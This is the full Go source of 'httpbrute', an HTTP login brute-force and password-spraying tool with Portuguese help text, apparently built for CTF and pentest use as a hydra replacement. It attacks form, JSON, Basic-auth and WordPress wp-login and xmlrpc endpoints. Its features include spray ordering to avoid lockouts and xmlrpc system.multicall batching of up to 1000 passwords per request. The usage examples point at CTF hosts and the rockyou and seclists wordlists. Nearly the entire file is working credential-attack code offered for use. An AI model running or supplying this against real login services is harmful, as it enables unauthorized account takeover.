package main

import (
	"bufio"
	"context"
	"crypto/tls"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"html"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

const version = "1.0"

const toolName = "httpbrute"

type ev map[string]any

var (
	jsonOut   bool
	jsonBegun bool
	jsonMu    sync.Mutex
	jsonW     *bufio.Writer
	jsonEnc   *json.Encoder
	jsonN     int
	jsonStart time.Time
)

func emit(kind string, fields ev) {
	if !jsonOut {
		return
	}
	fields["kind"] = kind
	fields["tool"] = toolName
	jsonMu.Lock()
	defer jsonMu.Unlock()
	if kind != "begin" && kind != "end" && kind != "log" {
		jsonN++
	}
	jsonEnc.Encode(fields)
	jsonW.Flush()
}

func emitBegin(argv []string) {
	if !jsonOut {
		return
	}
	jsonW = bufio.NewWriter(os.Stdout)
	jsonEnc = json.NewEncoder(jsonW)
	jsonStart = time.Now()
	if argv == nil {
		argv = []string{}
	}
	emit("begin", ev{"v": 1, "argv": argv, "start": jsonStart.UTC().Format(time.RFC3339)})
	jsonBegun = true
}

func emitEnd(ok bool, errMsg string) {
	if !jsonOut || !jsonBegun {
		return
	}
	jsonMu.Lock()
	n := jsonN
	jsonMu.Unlock()
	f := ev{"ok": ok, "count": n, "dur_ms": time.Since(jsonStart).Milliseconds()}
	if errMsg != "" {
		f["err"] = errMsg
	}
	emit("end", f)
	jsonBegun = false
}

type options struct {
	url         string
	mode        string
	body        string
	headers     []string
	cookies     string
	users       []string
	passwords   []string
	failStr     string
	successStr  string
	failCodes   map[int]bool
	okCodes     map[int]bool
	failSize    int
	threads     int
	rate        int
	timeout     time.Duration
	chunk       int
	continueAll bool
	spray       bool
	verbose     bool
	outFile     string
	proxy       string
	jsonOut     bool
}

func usage() {
	fmt.Fprintf(os.Stderr, `httpbrute %s — brute force / spray de login HTTP (substituto do hydra http-post-form)

USO
  httpbrute -u <url> -l <user>|-L <arquivo> -P <arquivo>|-p <senha> [opções]
  httpbrute -l admin -P senhas.txt <host> http-post-form "<caminho>:<corpo>:F=<falha>"   (forma hydra)

ALVO E CREDENCIAIS
  -u <url>         URL do formulário/endpoint (pode conter ^USER^ e ^PASS^)
  -l <usuario>     um usuário            | -L <arquivo>  lista de usuários
  -p <senha>       uma senha             | -P <arquivo>  lista de senhas
  -m <modo>        post-form | get-form | basic | json | wp-login | wp-xmlrpc
                                                              (padrão: post-form)
  -d <corpo>       corpo com marcadores (ex.: "log=^USER^&pwd=^PASS^")
  -H <"K: V">      header extra, repetível
  -b <cookies>     header Cookie

ORÁCULO (como reconhecer o acerto) — se nenhum for dado, calibra sozinho
  -F <texto>       texto que aparece na FALHA (igual ao F= do hydra)
  -S <texto>       texto que aparece no SUCESSO (igual ao S= do hydra)
  -fc <codigos>    códigos que significam falha (ex.: 200,401)
  -mc <codigos>    códigos que significam sucesso (ex.: 302)
  -fs <n>          tamanho de resposta que significa falha

DESEMPENHO
  -t <n>           requisições simultâneas                     (padrão: 16)
  -rate <n>        limite de requisições por segundo           (padrão: 0 = sem limite)
  -timeout <s>     timeout por requisição                      (padrão: 15)
  -chunk <n>       tentativas por POST no modo wp-xmlrpc       (padrão: 1000)
  -spray           inverte a ordem: uma senha para todos os usuários antes da próxima
                   (evita lockout; é o certo quando há política de bloqueio)
  -a               não para no primeiro acerto (testa tudo)
  -x <proxy>       proxy HTTP
  -v               mostra cada tentativa
  -o <arquivo>     grava os acertos
  -json            saída NDJSON no stdout (um evento por linha, para o motor);
                   sem a flag o stdout continua em texto. Progresso segue no stderr.
  -h, --help       esta ajuda

EXEMPLOS
  # WordPress via formulário, como na ctf-05
  httpbrute -u http://172.20.11.5/wordpress/wp-login.php -m wp-login \
            -l admin -P seclists/Passwords/Common-Credentials/10-million-password-list-top-100000.txt -t 30

  # WordPress via xmlrpc system.multicall (1000 senhas por requisição — MUITO mais rápido)
  httpbrute -u http://172.20.11.5/wordpress/xmlrpc.php -m wp-xmlrpc \
            -l magnus -P seclists/Passwords/Leaked-Databases/rockyou.txt -chunk 1000

  # forma hydra, compatível com o comando registrado em relatório
  httpbrute -l admin -P senhas.txt 172.20.11.5 http-post-form \
            "/wp-login.php:log=^USER^&pwd=^PASS^:F=Erro"

  # API JSON com spray (uma senha por vez em todos os usuários)
  httpbrute -u http://alvo/api/v1/login -m json -d '{"email":"^USER^","password":"^PASS^"}' \
            -L usuarios.txt -P senhas.txt -spray -mc 200 -t 20

  # HTTP Basic
  httpbrute -u http://alvo/admin/ -m basic -L usuarios.txt -P senhas.txt -mc 200
`, version)
}

func die(format string, a ...any) {
	fmt.Fprintf(os.Stderr, "httpbrute: "+format+"\n", a...)
	fmt.Fprintln(os.Stderr, `tente "httpbrute -h"`)
	emitEnd(false, fmt.Sprintf(format, a...))
	os.Exit(2)
}

func parseArgs(argv []string) *options {
	o := &options{mode: "post-form", threads: 16, timeout: 15 * time.Second, chunk: 1000,
		failCodes: map[int]bool{}, okCodes: map[int]bool{}, failSize: -1}
	var positional []string
	next := func(i *int, name string) string {
		if *i+1 >= len(argv) {
			die("a opção %s exige um valor", name)
		}
		*i++
		return argv[*i]
	}
	for i := 0; i < len(argv); i++ {
		a := argv[i]
		switch a {
		case "-h", "--help":
			usage()
			os.Exit(0)
		case "-u":
			o.url = next(&i, a)
		case "-m":
			o.mode = next(&i, a)
		case "-d":
			o.body = next(&i, a)
		case "-H":
			o.headers = append(o.headers, next(&i, a))
		case "-b":
			o.cookies = next(&i, a)
		case "-l":
			o.users = []string{next(&i, a)}
		case "-L":
			o.users = loadList(next(&i, a))
		case "-p":
			o.passwords = []string{next(&i, a)}
		case "-P":
			o.passwords = loadList(next(&i, a))
		case "-F":
			o.failStr = next(&i, a)
		case "-S":
			o.successStr = next(&i, a)
		case "-fc":
			for _, c := range strings.Split(next(&i, a), ",") {
				v, _ := strconv.Atoi(strings.TrimSpace(c))
				o.failCodes[v] = true
			}
		case "-mc":
			for _, c := range strings.Split(next(&i, a), ",") {
				v, _ := strconv.Atoi(strings.TrimSpace(c))
				o.okCodes[v] = true
			}
		case "-fs":
			o.failSize, _ = strconv.Atoi(next(&i, a))
		case "-t":
			o.threads, _ = strconv.Atoi(next(&i, a))
		case "-rate":
			o.rate, _ = strconv.Atoi(next(&i, a))
		case "-timeout":
			v, _ := strconv.Atoi(next(&i, a))
			o.timeout = time.Duration(v) * time.Second
		case "-chunk":
			o.chunk, _ = strconv.Atoi(next(&i, a))
		case "-spray":
			o.spray = true
		case "-a":
			o.continueAll = true
		case "-x":
			o.proxy = next(&i, a)
		case "-v":
			o.verbose = true
		case "-o":
			o.outFile = next(&i, a)
		case "-json", "--json":
			o.jsonOut = true
		case "-I", "-V", "-f":
		default:
			if strings.HasPrefix(a, "-") {
				die("opção desconhecida: %s", a)
			}
			positional = append(positional, a)
		}
	}

	if o.url == "" && len(positional) >= 3 {
		host, service, spec := positional[0], positional[1], positional[2]
		scheme := "http"
		if strings.HasPrefix(service, "https-") {
			scheme = "https"
		}
		parts := strings.Split(spec, ":")
		if len(parts) < 2 {
			die("formato hydra inválido; use \"/caminho:corpo:F=texto\"")
		}
		o.url = fmt.Sprintf("%s://%s%s", scheme, host, parts[0])
		o.body = parts[1]
		for _, cond := range parts[2:] {
			switch {
			case strings.HasPrefix(cond, "F="):
				o.failStr = cond[2:]
			case strings.HasPrefix(cond, "S="):
				o.successStr = cond[2:]
			}
		}
		if strings.Contains(service, "get-form") {
			o.mode = "get-form"
		} else {
			o.mode = "post-form"
		}
	}

	if o.url == "" {
		usage()
		fmt.Fprintln(os.Stderr, "\nhttpbrute: falta -u (ou a forma hydra <host> <serviço> \"<spec>\")")
		os.Exit(2)
	}
	if len(o.users) == 0 {
		usage()
		fmt.Fprintln(os.Stderr, "\nhttpbrute: falta -l/-L")
		os.Exit(2)
	}
	if len(o.passwords) == 0 {
		usage()
		fmt.Fprintln(os.Stderr, "\nhttpbrute: falta -p/-P")
		os.Exit(2)
	}
	switch o.mode {
	case "wp-login":
		if o.body == "" {
			o.body = "log=^USER^&pwd=^PASS^&wp-submit=Log+In&testcookie=1"
		}
		if o.failStr == "" && o.successStr == "" && len(o.okCodes) == 0 {
			o.okCodes[302] = true
		}
	case "post-form", "get-form", "json":
		if o.body == "" {
			die("o modo %s exige -d com o corpo (ex.: \"user=^USER^&pass=^PASS^\")", o.mode)
		}
	case "basic", "wp-xmlrpc":
	default:
		die("modo desconhecido: %s", o.mode)
	}
	if o.threads < 1 {
		o.threads = 1
	}
	if o.chunk < 1 {
		o.chunk = 1
	}
	return o
}

func loadList(path string) []string {
	fh, err := os.Open(path)
	if err != nil {
		die("lista %s: %v", path, err)
	}
	defer fh.Close()
	var out []string
	sc := bufio.NewScanner(fh)
	sc.Buffer(make([]byte, 1<<20), 1<<20)
	for sc.Scan() {
		l := strings.TrimRight(sc.Text(), "\r\n")
		if l != "" {
			out = append(out, l)
		}
	}
	if err := sc.Err(); err != nil {
		die("lendo %s: %v", path, err)
	}
	return out
}

type attempt struct{ user, pass string }

type brute struct {
	o          *options
	client     *http.Client
	found      []attempt
	mu         sync.Mutex
	done       int64
	errs       int64
	resp       int64
	instavel   int64
	lastEr     string
	start      time.Time
	stop       context.CancelFunc
	baseStatus int
	baseSize   int
	baseBody   string
}

func (b *brute) noteErr(err error) {
	atomic.AddInt64(&b.errs, 1)
	b.mu.Lock()
	b.lastEr = err.Error()
	b.mu.Unlock()
}

func (b *brute) endStatus() (bool, string) {
	if atomic.LoadInt64(&b.resp) > 0 || atomic.LoadInt64(&b.errs) == 0 {
		return true, ""
	}
	b.mu.Lock()
	last := b.lastEr
	b.mu.Unlock()
	return false, fmt.Sprintf("nenhuma resposta do alvo em %d tentativa(s): %s",
		atomic.LoadInt64(&b.errs), last)
}

func (b *brute) replacer(a attempt) *strings.Replacer {
	return strings.NewReplacer("^USER^", a.user, "^PASS^", a.pass,
		"^USER64^", base64.StdEncoding.EncodeToString([]byte(a.user)))
}

func (b *brute) do(ctx context.Context, a attempt) (status int, size int, body string, err error) {
	o := b.o
	rep := b.replacer(a)
	target := rep.Replace(o.url)
	payload := rep.Replace(o.body)

	var req *http.Request
	switch o.mode {
	case "get-form":
		sep := "?"
		if strings.Contains(target, "?") {
			sep = "&"
		}
		req, err = http.NewRequestWithContext(ctx, "GET", target+sep+payload, nil)
	case "basic":
		req, err = http.NewRequestWithContext(ctx, "GET", target, nil)
		if err == nil {
			req.Header.Set("Authorization", "Basic "+
				base64.StdEncoding.EncodeToString([]byte(a.user+":"+a.pass)))
		}
	case "json":
		req, err = http.NewRequestWithContext(ctx, "POST", target, strings.NewReader(payload))
		if err == nil {
			req.Header.Set("Content-Type", "application/json")
		}
	default:
		req, err = http.NewRequestWithContext(ctx, "POST", target, strings.NewReader(payload))
		if err == nil {
			req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		}
	}
	if err != nil {
		return 0, 0, "", err
	}
	req.Header.Set("User-Agent", "httpbrute/"+version)
	for _, h := range o.headers {
		k, v, ok := strings.Cut(rep.Replace(h), ":")
		if ok {
			req.Header.Set(strings.TrimSpace(k), strings.TrimSpace(v))
		}
	}
	if o.cookies != "" {
		req.Header.Set("Cookie", o.cookies)
	}
	resp, err := b.client.Do(req)
	if err != nil {
		return 0, 0, "", err
	}
	defer resp.Body.Close()
	data, err := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	if err != nil {
		return 0, 0, "", err
	}
	return resp.StatusCode, len(data), string(data), nil
}

func (b *brute) calibrate(ctx context.Context, user string) {
	var sts, szs []int
	var lastBody string
	var lastErr error
	for i := 0; i < 3; i++ {
		st, sz, body, err := b.do(ctx, attempt{user, fmt.Sprintf("senha-que-nao-existe-%d-a1b2c3d4", i)})
		if err != nil {
			lastErr = err
			continue
		}
		sts, szs, lastBody = append(sts, st), append(szs, sz), body
	}
	if len(sts) == 0 {
		fmt.Fprintf(os.Stderr, "[!] calibração falhou: %v\n", lastErr)
		return
	}
	b.baseStatus, b.baseSize, b.baseBody = sts[0], szs[0], lastBody
	if !(b.o.failStr == "" && b.o.successStr == "" && len(b.o.okCodes) == 0 && len(b.o.failCodes) == 0) {
		return
	}
	statusEstavel := true
	for _, s := range sts {
		if s != sts[0] {
			statusEstavel = false
		}
	}
	tamEstavel := true
	margem := szs[0] / 20
	if margem < 32 {
		margem = 32
	}
	for _, z := range szs {
		if d := z - szs[0]; d > margem || d < -margem {
			tamEstavel = false
		}
	}
	switch {
	case statusEstavel && tamEstavel:
		b.o.failCodes[sts[0]] = true
		b.o.failSize = szs[0]
		fmt.Fprintf(os.Stderr, "[*] calibração: falha = status %d, tamanho ~%d (%d amostras; use -F/-S/-mc para forçar outro oráculo)\n", sts[0], szs[0], len(sts))
	case statusEstavel:
		b.o.failCodes[sts[0]] = true
		fmt.Fprintf(os.Stderr, "[*] calibração: falha = status %d, mas o tamanho oscila entre amostras (%v) — tamanho desligado como oráculo; use -F/-S/-mc\n", sts[0], szs)
	default:
		fmt.Fprintf(os.Stderr, "[*] calibração: baseline instável (status %v) — não dá para calibrar sozinho; use -F/-S/-mc/-fc\n", sts)
	}
}

func (b *brute) success(status, size int, body string) bool {
	o := b.o
	if o.successStr != "" {
		return strings.Contains(body, o.successStr)
	}
	if o.failStr != "" {
		return !strings.Contains(body, o.failStr)
	}
	if len(o.okCodes) > 0 {
		return o.okCodes[status]
	}
	if len(o.failCodes) > 0 {
		if !o.failCodes[status] {
			return true
		}
		if o.failSize >= 0 && size != o.failSize {
			return true
		}
		return false
	}
	if o.failSize >= 0 {
		return size != o.failSize
	}
	return false
}

func (b *brute) hit(a attempt) {
	b.mu.Lock()
	b.found = append(b.found, a)
	b.mu.Unlock()
	if !jsonOut {
		fmt.Printf("[+] VALIDO  %s : %s\n", a.user, a.pass)
	}
	emit("cred", ev{
		"user":   a.user,
		"secret": a.pass,
		"type":   "password",
		"target": b.replacer(a).Replace(b.o.url),
		"valid":  true,
	})
	if !b.o.continueAll {
		b.stop()
	}
}

var ctlSeq int64

// controleNeg devolve um par improvável (usuário e senha aleatórios) para o
// controle negativo: nenhum alvo deve autenticá-lo.
func controleNeg() attempt {
	tok := strconv.FormatInt(atomic.AddInt64(&ctlSeq, 1), 36) + "-" + strconv.FormatInt(time.Now().UnixNano(), 36)
	return attempt{"nu-" + tok + "-x9q", "np-" + tok + "-z7w"}
}

// confirmar repete o acerto (tem de reproduzir) e manda um controle negativo: se
// uma credencial aleatória também "passa" no oráculo, ele não separa acerto de
// falha, então o acerto é descartado (incrementa b.instavel).
func (b *brute) confirmar(ctx context.Context, a attempt) bool {
	st, sz, body, err := b.do(ctx, a)
	if err != nil || !b.success(st, sz, body) {
		return false
	}
	c := controleNeg()
	st2, sz2, body2, err := b.do(ctx, c)
	if err == nil && b.success(st2, sz2, body2) {
		atomic.AddInt64(&b.instavel, 1)
		return false
	}
	return true
}

func main() {
	o := parseArgs(os.Args[1:])
	jsonOut = o.jsonOut
	emitBegin(os.Args[1:])
	sigCtx, cancel := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer cancel()
	ctx, stop := context.WithCancel(sigCtx)
	defer stop()

	tr := &http.Transport{
		Proxy:               http.ProxyFromEnvironment,
		TLSClientConfig:     &tls.Config{InsecureSkipVerify: true},
		MaxIdleConns:        o.threads * 2,
		MaxIdleConnsPerHost: o.threads * 2,
		MaxConnsPerHost:     o.threads * 2,
		IdleConnTimeout:     30 * time.Second,
		DialContext:         (&net.Dialer{Timeout: o.timeout, KeepAlive: 30 * time.Second}).DialContext,
	}
	if o.proxy != "" {
		u, err := url.Parse(o.proxy)
		if err != nil {
			die("proxy: %v", err)
		}
		tr.Proxy = http.ProxyURL(u)
	}
	client := &http.Client{Transport: tr, Timeout: o.timeout,
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}

	b := &brute{o: o, client: client, start: time.Now(), stop: stop}
	total := len(o.users) * len(o.passwords)
	fmt.Fprintf(os.Stderr, "[*] %d usuário(s) x %d senha(s) = %d tentativas — modo %s\n",
		len(o.users), len(o.passwords), total, o.mode)

	if o.mode == "wp-xmlrpc" {
		runXMLRPC(ctx, b)
	} else {
		b.calibrate(ctx, o.users[0])
		runForm(ctx, b, total)
	}

	fmt.Fprintf(os.Stderr, "[*] %d tentativa(s) em %.1fs (%d erros) — %d credencial(is)\n",
		atomic.LoadInt64(&b.done), time.Since(b.start).Seconds(), b.errs, len(b.found))
	if len(b.found) == 0 {
		fmt.Fprintln(os.Stderr, "[-] nada encontrado. Lembre: brute force quase nunca é o caminho pretendido — reveja o vetor.")
	}
	if o.outFile != "" && len(b.found) > 0 {
		var sb strings.Builder
		for _, f := range b.found {
			fmt.Fprintf(&sb, "%s:%s\n", f.user, f.pass)
		}
		if err := os.WriteFile(o.outFile, []byte(sb.String()), 0o600); err != nil {
			fmt.Fprintf(os.Stderr, "[!] -o: %v\n", err)
		}
	}
	if sigCtx.Err() != nil {
		emitEnd(false, "interrompido por sinal")
	} else {
		emitEnd(b.endStatus())
	}
	if len(b.found) == 0 {
		os.Exit(1)
	}
}

func runForm(ctx context.Context, b *brute, total int) {
	o := b.o
	jobs := make(chan attempt, o.threads*2)
	var wg sync.WaitGroup
	var limiter <-chan time.Time
	if o.rate > 0 {
		t := time.NewTicker(time.Second / time.Duration(o.rate))
		defer t.Stop()
		limiter = t.C
	}
	for i := 0; i < o.threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for a := range jobs {
				if ctx.Err() != nil {
					return
				}
				st, sz, body, err := b.do(ctx, a)
				n := atomic.AddInt64(&b.done, 1)
				if err != nil {
					b.noteErr(err)
					continue
				}
				atomic.AddInt64(&b.resp, 1)
				if o.verbose {
					fmt.Fprintf(os.Stderr, "    %s:%s -> %d (%d bytes)\n", a.user, a.pass, st, sz)
				}
				if b.success(st, sz, body) {
					if b.confirmar(ctx, a) {
						b.hit(a)
					} else if atomic.LoadInt64(&b.instavel) >= 3 {
						fmt.Fprintln(os.Stderr, "[!] três acertos seguidos derrubados pelo controle negativo: o oráculo não separa acerto de falha neste alvo — use -F/-S/-mc")
						emit("log", ev{"lvl": "warn", "msg": "oráculo instável; brute abortado"})
						b.stop()
						return
					} else if o.verbose {
						fmt.Fprintf(os.Stderr, "    candidato descartado (%s:%s) — não reproduziu ou controle negativo também passou\n", a.user, a.pass)
					}
				}
				if n%500 == 0 {
					fmt.Fprintf(os.Stderr, "[*] %d/%d tentativas (%.0f/s)\n",
						n, total, float64(n)/time.Since(b.start).Seconds())
				}
			}
		}()
	}
	go func() {
		defer close(jobs)
		outer, inner := o.users, o.passwords
		swap := o.spray
		if swap {
			outer, inner = o.passwords, o.users
		}
		for _, x := range outer {
			for _, y := range inner {
				a := attempt{x, y}
				if swap {
					a = attempt{y, x}
				}
				if limiter != nil {
					select {
					case <-limiter:
					case <-ctx.Done():
						return
					}
				}
				select {
				case jobs <- a:
				case <-ctx.Done():
					return
				}
			}
		}
	}()
	wg.Wait()
}

func runXMLRPC(ctx context.Context, b *brute) {
	o := b.o
	for _, user := range o.users {
		for i := 0; i < len(o.passwords); i += o.chunk {
			if ctx.Err() != nil {
				return
			}
			end := i + o.chunk
			if end > len(o.passwords) {
				end = len(o.passwords)
			}
			block := o.passwords[i:end]
			body, err := multicall(ctx, b, user, block)
			atomic.AddInt64(&b.done, int64(len(block)))
			if err != nil {
				b.noteErr(err)
				fmt.Fprintf(os.Stderr, "[!] bloco %d: %v\n", i, err)
				continue
			}
			atomic.AddInt64(&b.resp, 1)
			fmt.Fprintf(os.Stderr, "[*] %d/%d senhas para %s (%.0f/s)\n",
				end, len(o.passwords), user, float64(atomic.LoadInt64(&b.done))/time.Since(b.start).Seconds())
			if !blockHasHit(body) {
				continue
			}
			fmt.Fprintf(os.Stderr, "[*] bloco %d acusou acerto — isolando item a item\n", i)
			for _, p := range block {
				if ctx.Err() != nil {
					return
				}
				single, err := multicall(ctx, b, user, []string{p})
				if err == nil && blockHasHit(single) {
					b.hit(attempt{user, p})
					if !o.continueAll {
						return
					}
				}
			}
		}
	}
}

func blockHasHit(body string) bool {
	if strings.Contains(body, "isAdmin") || strings.Contains(body, "blogid") {
		return true
	}
	return !strings.Contains(body, "faultString")
}

func multicall(ctx context.Context, b *brute, user string, passwords []string) (string, error) {
	var sb strings.Builder
	sb.WriteString(`<?xml version="1.0"?><methodCall><methodName>system.multicall</methodName>` +
		`<params><param><value><array><data>`)
	for _, p := range passwords {
		sb.WriteString(`<value><struct>` +
			`<member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>` +
			`<member><name>params</name><value><array><data>` +
			`<value><string>` + html.EscapeString(user) + `</string></value>` +
			`<value><string>` + html.EscapeString(p) + `</string></value>` +
			`</data></array></value></member></struct></value>`)
	}
	sb.WriteString(`</data></array></value></param></params></methodCall>`)

	req, err := http.NewRequestWithContext(ctx, "POST", b.o.url, strings.NewReader(sb.String()))
	if err != nil {
		return "", err
	}
	req.Header.Set("Content-Type", "text/xml")
	req.Header.Set("User-Agent", "httpbrute/"+version)
	for _, h := range b.o.headers {
		if k, v, ok := strings.Cut(h, ":"); ok {
			req.Header.Set(strings.TrimSpace(k), strings.TrimSpace(v))
		}
	}
	cctx, cancel := context.WithTimeout(ctx, b.o.timeout+time.Duration(len(passwords)/50)*time.Second)
	defer cancel()
	resp, err := b.client.Do(req.WithContext(cctx))
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	data, err := io.ReadAll(io.LimitReader(resp.Body, 8<<20))
	if err != nil {
		return "", err
	}
	if resp.StatusCode == 405 || resp.StatusCode == 403 {
		return "", fmt.Errorf("xmlrpc bloqueado (status %d)", resp.StatusCode)
	}
	return string(data), nil
}
